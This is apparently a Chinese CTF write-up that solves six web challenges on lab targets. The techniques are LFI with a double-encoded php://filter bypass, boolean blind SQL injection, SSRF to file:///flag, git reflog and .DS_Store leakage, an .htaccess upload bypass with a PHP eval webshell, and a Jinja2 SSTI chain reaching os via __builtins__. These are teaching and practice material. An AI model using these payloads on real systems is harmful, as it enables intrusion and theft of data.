# WEEK3 WEB WRITE UP
## ez-chain
访问https://靶机地址/

    <?php
    header('Content-Type: text/html; charset=utf-8');
    function filter($file) {
        $waf = array('/',':','php','base64','data','zip','rar','filter','flag');
        foreach ($waf as $waf_word) {
            if (stripos($file, $waf_word) !== false) {
                echo "waf:".$waf_word;
                return false;
            }
        }
        return true;
    }

    function filter_output($data) {
        $waf = array('f');
        foreach ($waf as $waf_word) {
            if (stripos($data, $waf_word) !== false) {
                echo "waf:".$waf_word;
                return false;
            }
        }
        while (true) {
            $decoded = base64_decode($data, true);
            if ($decoded === false || $decoded === $data) {
                break;
            }
            $data = $decoded;
        }
        foreach ($waf as $waf_word) {
            if (stripos($data, $waf_word) !== false) {
                echo "waf:".$waf_word;
                return false;
            }
        }
        return true;
    }

    if (isset($_GET['file'])) {
        $file = $_GET['file'];
        if (filter($file) !== true) {
            die();
        }
        $file = urldecode($file);
        $data = file_get_contents($file);
        if (filter_output($data) !== true) {
            die();
        }
        echo $data;
    }
    highlight_file(__FILE__);

    ?>
可知，我们需要传参`file`，file会经过filter的筛选，所以file中不能包含filter中的waf的词汇，也就是`'/',':','php','base64','data','zip','rar','filter','flag'`

然后我们对file参数进行url解码 **(提示编码的方式)** <span style="color: grey;">_因为地址栏会自动进行一次url解码，所以我们使用双重URL编码绕过_</span> 然后读取解码后内容所指的文件，并将变量data赋值为文件中的字符串

下一步，data会经过filter_outpot的筛选，所以data中不能包含字符`f`，但是`flag`中已经有`f`了，所以我们需要进行编码，已知大部分flag基本是由16进制数和下划线组成，那么只需要对flag进行ROT13编码就能保证不出现任何的`f`

接下来我们开始尝试常见的flag位置：首先/flag
| file传参内容                             | url编码                                                                                                                      | 双重url编码                                                                                                                                                                                                          | 结果                      | hyw                   |
| ---------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------- | --------------------- |
| /flag                                    | %2f%66%6c%61%67                                                                                                              | %252f%2566%256c%2561%2567                                                                                                                                                                                            | waf:f                     | 说明flag确实在\flag中 |
| php://filter/string.rot13/resource=/flag | %70%68%70%3a%2f%2f%66%69%6c%74%65%72%2f%73%74%72%69%6e%67%2e<br>%72%6f%74%31%33%2f%72%65%73%6f%75%72%63%65%3d%2f%66%6c%61%67 | %2570%2568%2570%253a%252f%252f%2566%2569%256c%2574%2565%2572<br>%252f%2573%2574%2572%2569%256e%2567%252e%2572%256f%2574%2531<br>%2533%252f%2572%2565%2573%256f%2575%2572%2563%2565%253d%252f<br>%2566%256c%2561%2567 | synt{flag内容的ROT13编码} | 找到flag              |

接下来对synt{flag内容的ROT13编码}进行ROT13解码，得到flag{flag内容}

尝试提交，成功

---
## 白帽小K的故事（2）
访问https://靶机地址/

1. 过剧情，可知flag在数据库中，点击按钮进入跳转http://靶机地址/panel/
2. 发现默认查询amiya，点击EXECUTE QUERY，返回：找到了！干员: amiya
3. 进入提示http://靶机地址/hint/ 可知查询语句为`SELECT 1 from Terra.animal WHERE name = '$name'`，语句的意思是在Terra数据库中的animal表的name列里查询数据为$name的数据，并且提示盲注，猜测该题可能是布尔盲注，需要猜flag<span style="color: grey;">_（此处提示有误（？），测出来没有animal表，只有animals表）_</span>
4. 回到终端界面，先尝试确定waf，输入`'OR'1'='1`返回：**找到了**(真)；输入`'OR'1 '='1 `返回：**并没有这种干员**(假)；说明空格"` `"被过滤了，尝试用()替代空格，即`'OR'1()'='1()`返回：找到了.决定用()代替空格
5. 接下来测试数据库`'OR(database()=database())OR'1'=2`返回：**找到了**；说明数据库应该是MySQL
6. 然后我们查看animals表中有无flag<span style="color: grey;">_(下文的查询语句省略 ‘OR(*)OR'1'='1，*为查询语句)_ </span>
   1. 首先测试name列`EXISTS(SELECT(1)FROM(Terra.animals)WHERE(name)LIKE('flag%'))`返回：**并没有这种干员**；
   2. 下一步寻找是否存在列
      - 我们知道，MySQL的系统数据库为`information_schema`，数据库里有四个表`schemata`(数据库信息)、`tables`(表信息)、`columns`(列信息)、`statistics` 表(索引信息)
      - 测试Terra.animals中有多少列
       `(SELECT(COUNT(*))FROM(information_schema.columns)WHERE(TABLE_SCHEMA='Terra')AND(TABLE_NAME='animals'))=1`
       逐渐增大最后的数字，确定animals表一共4列
      - 测试常见列名**id**，可知第一列：
       `'EXISTS(SELECT(1)FROM(information_schema.columns)WHERE(TABLE_SCHEMA='Terra'AND(TABLE_NAME='animals')AND(ORDINAL_POSITION=1)AND(COLUMN_NAME='id')))`
       返回：**找到了**
      - 测试已知列名**name**，可知第二列：
       `'EXISTS(SELECT(1)FROM(information_schema.columns)WHERE(TABLE_SCHEMA='Terra'AND(TABLE_NAME='animals')AND(ORDINAL_POSITION=2)AND(COLUMN_NAME='name')))`
       返回：**找到了**
      - 寻找剩余两列
       `EXISTS(SELECT(1)FROM(information_schema.columns)WHERE(TABLE_SCHEMA='Terra'AND(TABLE_NAME='animals')AND(ORDINAL_POSITION=3)AND(SUBSTRING(COLUMN_NAME,1,1)='a')))`
       通过调整ORDINAL_POSITION和SUBSTRING的参数，可以找到第三列为**species**；第四列为**age**
   3. 在剩余的列中查找flag
      `EXISTS(SELECT(1)FROM(Terra.animals)WHERE(id)LIKE('flag%'))`更改查询条件的列名，发现均返回：**并没有这种干员**；说明flag不在animals表中
7. 下一步寻找flag是否在数据库Terra中，先查找Terra数据库中是否有其他表
   `(SELECT(COUNT(*))FROM(information_schema.tables)WHERE(TABLE_SCHEMA='Terra'))=1`返回：**找到了**；说明只有animals一个表
8. 再者寻找别的数据库，`(SELECT(COUNT(*))FROM(information_schema.schemata))=1`，逐渐增大最后数字，确定一共有6个数据库。已知MySQL一般会建立4个默认的数据库，分别是`information_schema`、`sys`、`performance_schema`、`mysql`;然后用`EXISTS(SELECT(1)FROM(information_schema.schemata)WHERE(SCHEMA_NAME='sys'))`分别确定这4个数据库存在
9. 现在我们找到了5个数据库，开始排查第6个数据库的名字，因为数据库按字母顺序排列
    `(SELECT(COUNT(*))FROM(information_schema.schemata)WHERE(SCHEMA_NAME<'Terra'))=0`返回：并没有这种干员；说明，第6个数据库的首字母大写，且在T之前；查询
    `EXISTS(SELECT(1)FROM(information_schema.schemata)WHERE(SUBSTRING(SCHEMA_NAME,1,1)='A'))`通过调整SUNSTRING的参数，可以找到数据库名为**Flag**
10. 同步骤7确定数据库有1个表，再同步骤6-2确定表名为flag，表只有一列，列名为flag
11. 使用如下语句，已知flag由16进制数+下划线`_`+花括号`{}`组成，提取flag
    `EXISTS(SELECT(1)FROM(Flag.flag)WHERE(flag)LIKE'flag{%')`
12. 提交验证，成功

---
## mygo!!!
访问https://靶机地址/

来到一个音乐播放器界面

提供了4首歌
- 春日影
- 诗超绊
- 迷星叫
- flag
  
查看html响应可知flag地址处标着<http://localhost/???>，说明我们应该查找flag的地址

使用dirsearch工具寻找当前目录下的文件，在bash输入`dirsearch -u http://靶机地址/ -e *,php,txt,mp3`

可以查询到存在**flag.php**

    你是外地人，我只要"本地"人
显然结合之前的内容，此处本地应该指的是http://localhost/ 或 127.0.0.1

回到index.php，我们可以看到\<script>标签中

    <script>
        const player = document.getElementById('player');
        document.querySelectorAll('.ghost-btn').forEach(btn => {
        btn.addEventListener('click', () => {
            const url = btn.getAttribute('data-url');
            // 通过 PHP 代理播放
            player.src = `index.php?proxy=${encodeURIComponent(url)}`;
            player.play();
        });
        });
    </script>
调用音乐文件是通过index.php?proxy={}来调用的，所以我们访问https://靶机地址/index.php?proxy=http://localhost/flag.php 进入到flag.php的界面

    <?php
    $client_ip = $_SERVER['REMOTE_ADDR'];

    // 只允许本地访问
    if ($client_ip !== '127.0.0.1' && $client_ip !== '::1') {
        header('HTTP/1.1 403 Forbidden');
        echo "你是外地人，我只要\"本地\"人";
        exit;
    }

    highlight_file(__FILE__);
    if (isset($_GET['soyorin'])) {
        $url = $_GET['soyorin'];

        echo "flag在根目录";
        // 普通请求
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, false); // 直接输出给浏览器
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_BUFFERSIZE, 8192);
        curl_exec($ch);
        curl_close($ch);
        exit;
    }

    ?>
阅读代码可知，我们要传一个名为soyorin的参数，直接输出soyorin传入的URL的内容到浏览器，并且flag在根目录。传入soyorin=file:///flag，界面即显示flag，尝试提交，成功

---
## 小E的秘密计划
    无论是临时的备份，还是版本管理上的小疏忽，甚至是Mac系统自动生成的文件，都可能成为你解开“Project X”秘密的关键......
访问https://靶机地址/ 发现

>tips：先找到网站备份文件

使用dirsearch工具寻找当前目录下的文件，在bash输入`dirsearch -u http://靶机地址/ -e *,zip,rar,7z,bak`，发现/css和/www.zip可访问，直接访问http://靶机地址/www.zip 下载压缩包，找到备份文件

解压后进入，发现有文件夹/css；文件夹/public-555edc76-9621-4997-86b9-01483a50293e；文件index.html，这联系上面dirsearch查到了/css，提示我们可以访问https://靶机地址/public-555edc76-9621-4997-86b9-01483a50293e 可以看到一个登录界面，以及提示
>tips: 默认密码使用uuid4生成，不可能被爆破

利用bash进入public-555edc76-9621-4997-86b9-01483a50293e文件夹，发现版本管理工具git的文件夹，在文件夹中利用bash执行`git log`展示版本历史记录，发现有**1389b47初始化**，**5f8ecc0新增提示**，**5fef682(HEAD -> master)删除提示**三个记录

分析各个记录
1. `git show 1389b47`
   * 发现了login.php的源代码
   * 发现了index.html的源代码
   * 发现login.php引用了一个user.php，但是user.php不存在
2. `git show 5f8ecc0`
   * 发现tips.txt
   * >tips：什么是branch
3. `git show 5fef682`同上
   
显然user.php从未被添加但是被引用，很可疑，联系提示branch(分支)，那么我们开始查找分支，`git branch`，发现只有master这一个分支，但是master分支只有删除提示，联想到可能有分支被删除了，我们查看日志`git reflog`
>5fef682 (HEAD -> master) HEAD@{0}: commit: 删除提示
5f8ecc0 HEAD@{1}: commit: 新增提示
1389b47 HEAD@{2}: checkout: moving from test to master
353b98f HEAD@{3}: commit: 测试，这个branch会删
1389b47 HEAD@{4}: checkout: moving from master to test
1389b47 HEAD@{5}: commit (initial): 初始化

可见还有一个test分支但是被删除,我们重塑这个分支`git branch test 353b98f`，然后回复原本的提交`git checkout test`，接着显示提交的内容`git show`，返回

    <?php

    function getUserData() {
        return [
            'username' => 'admin',
            'password' => 'f75cc3eb-21e0-4713-9c30-998a8edb13de'
        ];
    }
现在我们获得账密了，前往提交，自动跳转http://靶机地址/secret-1c84a90c-d114-4acd-b799-1bc5a2b7be50/
界面显示：
>恭喜你，离flag只差一步了。提示：小E拿mac写的这段代码。这会泄露什么吗？

想到题目中的提示：Mac系统自动生成的文件，可知需要.DS_Store文件(也可以通过dirsearch查找到文件)，访问http://靶机地址/secret-1c84a90c-d114-4acd-b799-1bc5a2b7be50/.DS_Store 可以下载到.DS_Store文件，接下来打开运行macOS的电脑，导入.DS_Store文件，运行`file .DS_Store`或者使用python程序

    from ds_store import DSStore

    with DSStore.open('.DS_Store', 'r') as store:
        for entry in store:
            if hasattr(entry, 'filename'):
                print(f"{entry.filename}")
查看/运行结果：ffffllllaaaagggg114514；这显然不是flag，想半天没招了，尝试访问http://靶机地址/secret-1c84a90c-d114-4acd-b799-1bc5a2b7be50/ffffllllaaaagggg114514 ，最终显示flag{flag内容}

尝试提交，成功。

---
## mirror_gate
    小M是一名安全爱好者，他为自己搭建了一个个人文件上传服务。他声称：“我的服务器只允许上传合法且安全的文件，其他任何类型的文件都会被无情地拒绝！”

    然而，真的是这样吗？请设法找出他系统中的应用配置缺陷，突破上传限制。
访问https://靶机地址/

根据提示，我们应该找出应用设置缺陷

随意上传一个普通的txt文件，找到其上传到的地址为https://靶机地址/uploads/时间_文件名.txt ；那么直接访问https://靶机地址/uploads/ 显示![Apache](Apache.png)

可知网页建立在Apache服务器上，又知道.htaccess是Apache Web服务器的配置文件，我们访问https://靶机地址/uploads/.htaccess 可以看到以下内容
>AddType application/x-httpd-php .webp

意思是将.webp图片当成php文件来执行

那么我们上传一个.webp文件，内容是<?php @eval($_POST["cmd"]);

发现被拦截，接下来尝试绕过，首先尝试大小写绕过，将内容改为<?PHP @EVAL($_POST["cmd"]);，成功上传

接下来打开文件所在网页，使用蚁剑托管，可以在网站根目录中找到flag.php和icq_flag.txt文件
![antsword](antsword.png)
任意一个双击打开均可获得flag，尝试提交，成功

---
## who'ssti
下载附件并访问https://靶机地址/

阅读题目名称猜测是SSTI漏洞

阅读附件app.py可知我们需要调用func_List中随机抽出的5个need_list函数名所指的函数

因为给了附件app.py我们可以本地运行flask来进行调试，并可以查看控制台输出

将`#print(func_name)`中注释符删除，开始调试

运行`flask run`

输入{{7*7}},控制台输出调用的函数与数字`49`确定ssti漏洞存在

接下来构建SSTI利用链获取 __builtins__ 访问权限

    {% set b = ''.__class__.__mro__[1].__subclasses__()[N].__init__.__globals__['__builtins__'] %}
N的数值需要测试

然后针对不同的需求，找到python不同模块中的函数
| 函数名            | 模块       | payload                                                     |
| ----------------- | ---------- | ----------------------------------------------------------- |
| get_close_matches | difflib    | {{ b._\_import__('difflib').get_close_matches('a',['a']) }} |
| dedent            | textwrap   | {{ b._\_import__('textwrap').dedent(' a') }}                |
| fmean             | statistics | {{ b._\_import__('statistics').fmean([1,2,3]) }}            |
| listdir           | os         | {{ b._\_import__('os').listdir('.') }}                      |
| search            | re         | {{ b._\_import__('re').search('a','a')}}                    |
| randint           | random     | {{ b._\_import__('random').randint(1, 10) }}                |
| load              | numpy      | {{ b._\_import__('numpy').load }}                           |
| sum               | numpy      | {{ b._\_import__('numpy').sum([1,2,3]) }}                   |
| findall           | re         | {{ b._\_import__('re').search('a','a') }}                   |
| mean              | numpy      | {{ b._\_import__('numpy').mean([1, 2, 3, 4, 5]) }}          |
| choice            | random     | {{ b._\_import__('random').choice(['a']) }}                 |



多次测试可得，N取202、250等值时均可成功调用

调用全部的输出后，返回 json：{"flag":"flag{flag值}"}

尝试提交，成功

